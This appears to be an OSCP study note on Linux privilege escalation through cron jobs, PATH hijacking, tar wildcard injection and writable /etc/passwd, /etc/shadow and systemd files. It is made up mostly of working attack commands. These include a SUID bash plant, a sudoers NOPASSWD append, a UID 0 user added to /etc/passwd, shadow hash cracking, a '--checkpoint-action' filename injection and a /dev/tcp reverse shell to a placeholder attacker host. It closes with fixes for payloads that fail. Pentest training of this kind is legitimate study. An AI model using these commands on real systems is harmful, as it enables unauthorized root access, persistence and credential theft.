---
tags: [oscp, privesc, linux, cron, path-hijack]
aliases: [Cron Jobs, PATH Hijack, Writable passwd, Wildcard Injection]
---

# :LiAlarmClock: Cron, PATH & Writable Files

Back to [[00 - Linux PrivEsc MOC]]

Root runs something on a schedule or trusts a file you can edit → you run as root.

## :LiClock: Cron jobs

### Enumerate
```bash
cat /etc/crontab

ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/

cat /etc/cron.d/*

:: current user
crontab -l

ls -la /var/spool/cron/crontabs/ 2>/dev/null

:: BEST: watch live with pspy (no root needed)
./pspy64
```
> [!tip] **pspy** reveals cron commands and PIDs you can't read in crontab files (other users' crontabs). Run it and watch for root-executed scripts on an interval.

### Exploit 1 — writable script run by root
```bash
:: crontab shows: * * * * * root /opt/backup.sh
:: world-writable?
ls -la /opt/backup.sh

echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/backup.sh

:: wait for the cron tick, then:
:: root shell
/tmp/rootbash -p
```
Alternative payloads:
```bash
:: reverse shell
echo 'bash -i >& /dev/tcp/<KALI>/443 0>&1' >> /opt/backup.sh

echo 'echo "attacker ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers' >> /opt/backup.sh
```

### Exploit 2 — PATH hijack in cron
If `/etc/crontab` sets `PATH=/home/user:/usr/bin` **and** the job calls a binary by **relative name** (e.g., `backup` not `/usr/bin/backup`), drop a malicious binary earlier in that PATH.
```bash
:: crontab: PATH=/tmp:/usr/bin ... * * * * * root overwrite.sh  (calls `tar` without full path)
cd /tmp

echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > tar

chmod +x tar

:: wait → /tmp/rootbash -p
```

### Exploit 3 — wildcard injection (tar/rsync/chown in cron)
A cron job like `tar czf /backup.tar.gz *` in a writable dir lets you inject tar options as filenames.
```bash
cd /writable/dir

echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh

touch -- '--checkpoint=1'

touch -- '--checkpoint-action=exec=sh shell.sh'

:: when root's tar runs the wildcard, it executes shell.sh as root
```
> [!note] Same idea works with `chown`/`chmod` `--reference=` and `rsync -e`. GTFOBins lists the exact wildcard tricks per binary.

## :LiPencil: Writable /etc/passwd

If `/etc/passwd` is writable, add a root-equivalent user.
```bash
:: writable by you?
ls -la /etc/passwd

:: Generate a password hash
:: -> $1$abc$...
openssl passwd -1 -salt abc password123

:: Append a UID 0 user
echo 'hacker:$1$abc$t>HASH<:0:0:root:/root:/bin/bash' >> /etc/passwd

:: password123 → root
su hacker
```
> [!tip] Even if you can't overwrite the whole file, an **append** is enough. Some boxes leave `/etc/passwd` with an empty-password root-equivalent legacy field — test `su` with no password too.

## :LiFolders: Writable /etc/shadow or readable /etc/shadow
```bash
ls -la /etc/shadow

:: Readable? crack it:
:: (copy both to kali)
unshadow /etc/passwd /etc/shadow > un.txt

:: → [[00 - Password Attacks MOC|Password Attacks]]
john --wordlist=rockyou.txt un.txt

:: Writable? replace root's hash with a known one (openssl passwd -6 ...)
```

## :LiFolder: Other writable-file paths
```bash
find / -writable -type f 2>/dev/null | grep -vE "^/proc|^/sys"

:: Service unit files writable? → systemd service escalation
ls -la /etc/systemd/system/*.service

:: A root service with a writable ExecStart target = root
```
> [!tip] Writable `.service` file or its `ExecStart` binary → edit → `sudo systemctl restart <svc>` (if allowed) or wait for a reboot/timer.

Next → [[05 - Linux Credentials and Capabilities]] and [[06 - Kernel NFS Docker and Misc]].

## :LiTriangleAlert: Common errors & fixes

> [!bug] Edited a cron script but nothing happens
> - You may not have waited a full interval. Check the schedule (`* * * * *` = every minute). Watch with `pspy64` to confirm it actually runs.
> - The job runs as a **non-root** user — check the user field in `/etc/crontab`. You only get that user.
> - You edited the wrong file (a copy/symlink). Confirm the exact path the cron line calls.

> [!bug] `pspy` shows nothing interesting
> Run it longer (some jobs are every 5–15 min). Use `./pspy64 -pf -i 1000` for file + process events. Also check per-user crontabs you couldn't read before.

> [!bug] Script isn't writable but the job still looks exploitable
> - Is the script's **parent directory** writable? You may be able to replace the whole file.
> - Does the job use a **relative command name** + a writable `PATH` entry? → PATH hijack.
> - Is it a wildcard job (`tar *`, `chown *`) in a writable dir? → wildcard injection.

> [!bug] Wildcard injection didn't fire
> Order and filenames matter. The malicious `--checkpoint`/`--checkpoint-action` files must sit in the dir the cron `tar` globs, and your action script must be executable/readable. Recheck the exact cron command and cwd.

> [!bug] Appended a UID-0 user to `/etc/passwd` but `su` fails
> The hash field format must match. Use `openssl passwd -1` (md5) or `-6` (sha512) and paste the **full** `$id$salt$hash`. No stray spaces. Field order: `name:hash:0:0:...:/bin/bash`.

> [!bug] `/tmp/rootbash -p` says permission denied / not SUID
> The cron job that was meant to `chmod +s` hasn't run yet, or ran as non-root. Confirm with `ls -la /tmp/rootbash` (should be `-rwsr-sr-x root root`). Wait for the tick or fix the payload.
